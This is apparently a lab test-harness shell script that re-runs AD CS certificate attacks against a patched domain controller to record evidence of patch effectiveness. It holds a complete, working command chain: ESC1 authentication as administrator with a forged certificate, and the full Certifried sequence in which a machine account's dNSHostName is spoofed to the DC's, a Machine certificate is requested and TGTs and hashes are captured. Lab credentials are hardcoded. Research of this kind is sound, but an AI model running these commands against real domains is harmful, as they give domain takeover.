#!/usr/bin/env bash
# Item 80: fill the patched-latest evidence gap. Re-captures, on the restored
# patched-latest branch, the SCBE=2 esc1sid TGT and the Certifried row
# (dNSHostName 0000200B, the Machine certificate and the cf$ TGT), with the
# branch health and the verified SCBE state.
set -uo pipefail
BR=patched-latest
. "$(dirname "$0")/lib.sh"
OUT="$BASE/evidence/02-config/2C/patched-latest"; mkdir -p "$OUT"; cd "$LAB"
snap=$("$VBM" showvminfo "$DC01_NAME" --machinereadable 2>/dev/null | tr -d '\r' | sed -n 's/^CurrentSnapshotName="\(.*\)"/\1/p')
[ "$snap" = "patched-latest" ] || { echo "WRONG BRANCH: DC01 is at $snap"; exit 2; }
r3_push_ps
: > "$OUT/rerun-run.log"

kali_rerun() { SSH_ASKPASS="$ASKPASS" SSH_ASKPASS_REQUIRE=force setsid ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=20 "$KALI" "export PATH=\$HOME/.local/bin:\$HOME/cep/bin:\$PATH; unset KRB5CCNAME; mkdir -p /tmp/r3/latest; cd /tmp/r3/latest; $1" 2>/dev/null; }
wait_warm() { local d=$(( $(date +%s) + 2400 )) i=0
  while [ "$(date +%s)" -lt "$d" ]; do i=$((i+1))
    kali_rerun "rm -f wtest.pfx; timeout 120 certipy req -u alice@lab.local -p 'P@ssw0rd-alice' -ca LAB-CA01-CA -dc-ip 10.0.0.10 -ns 10.0.0.10 -target 10.0.0.11 -template User -out wtest > wtest-req.txt 2>&1; echo RC=\$? >> wtest-req.txt"
    if kali_rerun "grep -q 'Successfully requested certificate' wtest-req.txt" >/dev/null 2>&1; then log "CA warm at $i"; return 0; fi
    log "CA cold at $i"; sleep 60; done; return 1; }

log "branch health"
gc "$DC01_NAME" 180000 -Command "
\$u=(Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion'); 'DC01_UBR='+\$u.UBR;
'kdcsvc='+(Get-Item C:\Windows\System32\kdcsvc.dll).VersionInfo.FileVersion;
foreach(\$p in @(@{p='HKLM:\SYSTEM\CurrentControlSet\Services\Kdc';n='StrongCertificateBindingEnforcement'},@{p='HKLM:\SYSTEM\CurrentControlSet\Control\SecurityProviders\Schannel';n='CertificateMappingMethods'})){\$v=(Get-ItemProperty \$p.p -Name \$p.n -ErrorAction SilentlyContinue).(\$p.n); if(\$null -eq \$v){\$p.n+'=ABSENT'}else{\$p.n+'='+\$v}};
'kdc_status='+(Get-Service Kdc).Status" | tee "$OUT/rerun-dc-health.txt"
gc "$CA01_NAME" 180000 -Command "
\$u=(Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion'); 'CA01_UBR='+\$u.UBR;
'certsrv='+(Get-Item C:\Windows\System32\certsrv.exe).VersionInfo.FileVersion;
\$cfg='HKLM:\SYSTEM\CurrentControlSet\Services\CertSvc\Configuration';
\$ca=Get-ChildItem \$cfg | Where-Object {\$_.PSChildName -ne 'Configuration'} | Select-Object -First 1; 'CA='+\$ca.PSChildName;
\$m=Get-ChildItem (Join-Path \$ca.PSPath 'PolicyModules') | Select-Object -First 1;
'EditFlags='+(Get-ItemProperty \$m.PSPath -Name 'EditFlags' -ErrorAction SilentlyContinue).EditFlags;
'DisableExtensionList='+((Get-ItemProperty \$m.PSPath -Name 'DisableExtensionList' -ErrorAction SilentlyContinue).DisableExtensionList -join ';');
'certsrv_status='+(Get-Service CertSvc).Status" | tee "$OUT/rerun-ca-health.txt"

wait_warm || log "warm wait failed"
set_dc 2 '' 80-latest | tail -4 | tee -a "$OUT/rerun-run.log"
cp "$OUT/state-dc-80-latest.txt" "$OUT/rerun-state-scbe2.txt" 2>/dev/null

log "SCBE=2 esc1sid TGT"
put_kali() { SSH_ASKPASS="$ASKPASS" SSH_ASKPASS_REQUIRE=force setsid ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null kali@10.0.1.154 "cat > $1" < "$2" 2>/dev/null; }
put_kali /tmp/r3/latest/esc1sid.pfx "$OUT/esc1sid.pfx"
kali_rerun "rm -f esc1sid.ccache; KRB5CCNAME=/tmp/r3/latest/esc1sid.ccache timeout 150 certipy auth -pfx esc1sid.pfx -username administrator -domain lab.local -dc-ip 10.0.0.10 -ns 10.0.0.10 > esc1sid-auth-2-rerun.txt 2>&1; echo RC=\$? >> esc1sid-auth-2-rerun.txt"
kali_rerun "cp esc1sid-auth-2-rerun.txt /tmp/r3/latest/ 2>/dev/null; true"
SSH_ASKPASS="$ASKPASS" SSH_ASKPASS_REQUIRE=force setsid ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null kali@10.0.1.154 "cat /tmp/r3/latest/esc1sid-auth-2-rerun.txt" 2>/dev/null > "$OUT/esc1sid-auth-2-rerun.txt"

log "Certifried: create/update/req/auth/delete"
kali_rerun "certipy account delete -u alice@lab.local -p 'P@ssw0rd-alice' -user 'CF02\$' -dc-ip 10.0.0.10 -ns 10.0.0.10 > cf-delete-old.txt 2>&1; true"
kali_rerun "timeout 150 certipy account create -u alice@lab.local -p 'P@ssw0rd-alice' -user 'CF02\$' -pass 'FakePass123!' -dc-ip 10.0.0.10 -ns 10.0.0.10 > cf-create-rerun.txt 2>&1; echo RC=\$? >> cf-create-rerun.txt"
kali_rerun "timeout 150 certipy account update -u alice@lab.local -p 'P@ssw0rd-alice' -user 'CF02\$' -dns dc01.lab.local -dc-ip 10.0.0.10 -ns 10.0.0.10 > cf-update-rerun.txt 2>&1; echo RC=\$? >> cf-update-rerun.txt"
kali_rerun "rm -f cf.pfx; timeout 180 certipy req -u 'CF02\$' -p 'FakePass123!' -ca LAB-CA01-CA -dc-ip 10.0.0.10 -ns 10.0.0.10 -target 10.0.0.11 -template Machine -out cf > cf-req-rerun.txt 2>&1; echo RC=\$? >> cf-req-rerun.txt"
kali_rerun "rm -f cf.ccache; KRB5CCNAME=/tmp/r3/latest/cf.ccache timeout 150 certipy auth -pfx cf.pfx -dc-ip 10.0.0.10 -ns 10.0.0.10 > cf-auth-rerun.txt 2>&1; echo RC=\$? >> cf-auth-rerun.txt"
kali_rerun "timeout 120 certipy account delete -u alice@lab.local -p 'P@ssw0rd-alice' -user 'CF02\$' -dc-ip 10.0.0.10 -ns 10.0.0.10 > cf-delete-rerun.txt 2>&1; echo RC=\$? >> cf-delete-rerun.txt"

for f in esc1sid-auth-2-rerun cf-create-rerun cf-update-rerun cf-req-rerun cf-auth-rerun cf-delete-rerun; do
    SSH_ASKPASS="$ASKPASS" SSH_ASKPASS_REQUIRE=force setsid ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null kali@10.0.1.154 "cat /tmp/r3/latest/$f.txt" 2>/dev/null > "$OUT/$f.txt"
done
set_dc 2 0x18 80-restore >/dev/null 2>&1

{
  echo "item80 patched-latest re-run, date=$(date '+%d/%m/%Y %H:%M:%S')"
  echo "--- health ---"; cat "$OUT/rerun-dc-health.txt" "$OUT/rerun-ca-health.txt" 2>/dev/null
  echo "--- SCBE=2 state ---"; grep -aE 'after_scbe|after_cmm' "$OUT/rerun-state-scbe2.txt" 2>/dev/null
  echo "--- esc1sid SCBE=2 ---"; grep -aE 'Got TGT|Got hash|KDC_ERR|mismatch|RC=' "$OUT/esc1sid-auth-2-rerun.txt" 2>/dev/null | head -6
  echo "--- Certifried ---"; for f in cf-create-rerun cf-update-rerun cf-req-rerun cf-auth-rerun; do echo "[$f]"; grep -aE 'Successfully|Request ID|0000200B|CONSTRAINT|Got TGT|Got hash|error|Error|RC=' "$OUT/$f.txt" 2>/dev/null | head -5; done
} > "$OUT/rerun-summary.txt"
cat "$OUT/rerun-summary.txt"
echo "RESULT: ITEM80_DONE"
